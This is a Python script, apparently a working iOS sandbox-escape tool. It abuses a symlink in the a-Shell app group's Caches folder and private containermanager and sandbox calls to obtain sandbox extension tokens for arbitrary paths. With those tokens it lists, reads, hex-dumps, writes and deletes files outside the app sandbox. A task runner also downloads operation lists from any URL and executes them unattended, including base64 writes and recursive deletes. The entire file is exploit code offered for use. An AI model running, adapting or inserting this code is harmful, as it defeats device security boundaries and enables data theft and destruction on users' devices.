#!/usr/bin/env python3
# wqrun.py v17 — worse_query runner + task executor (JSON/text từ URL hoặc file)
import os, sys, ctypes, shutil, stat, argparse, urllib.request, json, base64

GROUP_ID = "group.AsheKube.a-Shell"
APPGROUP = "/private/var/mobile/Containers/Shared/AppGroup/92AF9389-16DE-4834-9D32-9B32AB0F8639"
CACHES = f"{APPGROUP}/Library/Caches"
FLAGS = [("std", 0x0000008000000000), ("legacy", 0x0000008100000000)]

_cm = _xpc = _sb = None

def _load():
    global _cm, _xpc, _sb
    if _cm is not None: return
    _cm = ctypes.CDLL("/usr/lib/system/libsystem_containermanager.dylib")
    _xpc = ctypes.CDLL("/usr/lib/system/libxpc.dylib")
    _sb = ctypes.CDLL("/usr/lib/system/libsystem_sandbox.dylib")
    _cm.container_query_create.restype = ctypes.c_void_p; _cm.container_query_create.argtypes = []
    _cm.container_query_set_class.restype = None; _cm.container_query_set_class.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
    _cm.container_query_set_group_identifiers.restype = None; _cm.container_query_set_group_identifiers.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
    _cm.container_query_operation_set_part.restype = None; _cm.container_query_operation_set_part.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
    _cm.container_query_operation_set_flags.restype = None; _cm.container_query_operation_set_flags.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
    _cm.container_query_get_single_result.restype = ctypes.c_void_p; _cm.container_query_get_single_result.argtypes = [ctypes.c_void_p]
    _cm.container_query_free.restype = None; _cm.container_query_free.argtypes = [ctypes.c_void_p]
    _cm.container_copy_sandbox_token.restype = ctypes.c_char_p; _cm.container_copy_sandbox_token.argtypes = [ctypes.c_void_p]
    _xpc.xpc_string_create.restype = ctypes.c_void_p; _xpc.xpc_string_create.argtypes = [ctypes.c_char_p]
    _sb.sandbox_extension_consume.restype = ctypes.c_int64; _sb.sandbox_extension_consume.argtypes = [ctypes.c_char_p]
    _sb.sandbox_extension_release.restype = ctypes.c_int; _sb.sandbox_extension_release.argtypes = [ctypes.c_int64]

def _cleanup():
    try:
        if os.path.islink(CACHES): os.unlink(CACHES)
        elif os.path.isdir(CACHES): shutil.rmtree(CACHES)
        elif os.path.exists(CACHES): os.unlink(CACHES)
        os.makedirs(CACHES, exist_ok=True)
    except OSError: pass

def grant(path):
    _load()
    path = os.path.abspath(path)
    if path.startswith("/var/"): path = "/private" + path
    for _name, fl in FLAGS:
        try:
            _cleanup(); os.symlink(path, CACHES)
        except OSError: continue
        q = _cm.container_query_create()
        if q:
            ident = _xpc.xpc_string_create(GROUP_ID.encode())
            _cm.container_query_set_class(q, 7)
            _cm.container_query_set_group_identifiers(q, ident)
            _cm.container_query_operation_set_part(q, 3)
            _cm.container_query_operation_set_flags(q, fl)
            r = _cm.container_query_get_single_result(q)
            tok = _cm.container_copy_sandbox_token(r) if r else None
            _cm.container_query_free(q)
            if tok:
                h = _sb.sandbox_extension_consume(tok)
                _cleanup()
                if h >= 0: return h
        _cleanup()
    return None

def release(h):
    if h and h >= 0: _sb.sandbox_extension_release(h)

def ls(path):
    h = grant(path)
    if h is None: raise PermissionError(f"cannot grant {path}")
    try:
        out = []
        for name in sorted(os.listdir(path)):
            fp = os.path.join(path, name); st = os.lstat(fp)
            kind = "d" if stat.S_ISDIR(st.st_mode) else ("l" if stat.S_ISLNK(st.st_mode) else "-")
            out.append((name, kind, st.st_uid, st.st_size))
        return out
    finally: release(h)

def read(path, max_bytes=1024*1024):
    parent = os.path.dirname(os.path.abspath(path))
    h = grant(parent)
    if h is None: raise PermissionError(f"cannot grant {parent}")
    try:
        with open(path, "rb") as f: return f.read(max_bytes)
    finally: release(h)

def write(path, data):
    if isinstance(data, str): data = data.encode()
    parent = os.path.dirname(os.path.abspath(path))
    h = grant(parent)
    if h is None: raise PermissionError(f"cannot grant {parent}")
    try:
        with open(path, "wb") as f: f.write(data)
        return len(data)
    finally: release(h)

def hexdump(data, offset=0):
    for i in range(0, len(data), 16):
        row = data[i:i+16]
        hp = " ".join(f"{b:02x}" for b in row)
        asc = "".join(chr(b) if 32 <= b < 127 else "." for b in row)
        print(f"{offset+i:08x}  {hp:<48}  {asc}")

def load_task(src):
    if src.startswith("http://") or src.startswith("https://"):
        print(f"[*] tải task: {src}", flush=True)
        with urllib.request.urlopen(src, timeout=15) as r: text = r.read().decode("utf-8", "replace")
    elif os.path.isfile(src):
        print(f"[*] đọc file: {src}", flush=True)
        with open(src, "r", encoding="utf-8", errors="replace") as f: text = f.read()
    else:
        text = src
    text = text.strip()
    if text.startswith("{"): return json.loads(text), "json"
    return text, "text"

def execute_op(op):
    kind = op.get("op", "")
    try:
        if kind == "ls":
            for name, k, uid, size in ls(op["path"]):
                print(f"  {k} uid={uid} size={size:>8} {name}")
        elif kind == "cat":
            d = read(op["path"])
            try: print(d.decode("utf-8"))
            except UnicodeDecodeError: print(f"[binary {len(d)}b]")
        elif kind == "read":
            d = read(op["path"]); print(f"  read {len(d)} bytes")
            if "save" in op:
                sp = os.path.expanduser(op["save"])
                os.makedirs(os.path.dirname(sp) or ".", exist_ok=True)
                with open(sp, "wb") as f: f.write(d)
                print(f"  saved: {sp}")
        elif kind == "hex":
            d = read(op["path"]); off = int(op.get("offset", 0)); ln = int(op.get("length", 256))
            hexdump(d[off:off+ln], off)
        elif kind == "stat":
            st = os.lstat(op["path"])
            print(f"  uid={st.st_uid} size={st.st_size} mode={oct(st.st_mode & 0o7777)}")
        elif kind == "write":
            data = base64.b64decode(op["data_b64"]) if "data_b64" in op else op.get("data", "").encode()
            n = write(op["path"], data); print(f"  wrote {n} bytes")
        elif kind == "write_b64":
            n = write(op["path"], base64.b64decode(op["data_b64"])); print(f"  wrote {n} bytes")
        elif kind == "rm":
            p = op["path"]; parent = os.path.dirname(os.path.abspath(p))
            h = grant(parent)
            if h is None: raise PermissionError(f"cannot grant {parent}")
            try:
                if os.path.isdir(p): shutil.rmtree(p)
                else: os.unlink(p)
                print(f"  removed {p}")
            finally: release(h)
        else: print(f"  unknown op: {kind}")
    except Exception as e: print(f"  ERROR: {e}")

def run_task(src, dry_run=False):
    task, fmt = load_task(src)
    print(f"[*] format={fmt} dry-run={dry_run}", flush=True)
    if fmt == "json":
        ops = task.get("ops", [])
        print(f"[*] name={task.get('name', '(unnamed)')} — {len(ops)} ops", flush=True)
        for i, op in enumerate(ops):
            print(f"\n[{i+1}/{len(ops)}] {op.get('op')}", flush=True)
            if dry_run: print(f"  {op}"); continue
            execute_op(op)
    else:
        lines = [l.strip() for l in task.splitlines() if l.strip() and not l.startswith("#")]
        print(f"[*] {len(lines)} dòng", flush=True)
        for i, line in enumerate(lines):
            print(f"\n[{i+1}/{len(lines)}] {line}", flush=True)
            if dry_run: continue
            parts = line.split(None, 2)
            op = {"op": parts[0]}
            if len(parts) > 1: op["path"] = parts[1]
            if len(parts) > 2: op["data"] = parts[2]
            execute_op(op)

def main():
    ap = argparse.ArgumentParser(prog="wqrun.py")
    sub = ap.add_subparsers(dest="cmd", required=True)
    a = sub.add_parser("ls"); a.add_argument("path")
    a = sub.add_parser("cat"); a.add_argument("path")
    a = sub.add_parser("write"); a.add_argument("path"); a.add_argument("content")
    a = sub.add_parser("run"); a.add_argument("src"); a.add_argument("--dry-run", action="store_true")
    args = ap.parse_args()
    if args.cmd == "ls":
        for name, kind, uid, size in ls(args.path):
            print(f"  {kind} uid={uid} size={size:>8} {name}")
    elif args.cmd == "cat":
        d = read(args.path)
        try: print(d.decode("utf-8"))
        except UnicodeDecodeError: print(f"[binary {len(d)}b]")
    elif args.cmd == "write":
        print(f"wrote {write(args.path, args.content)} bytes")
    elif args.cmd == "run":
        run_task(args.src, args.dry_run)

if __name__ == "__main__":
    main()
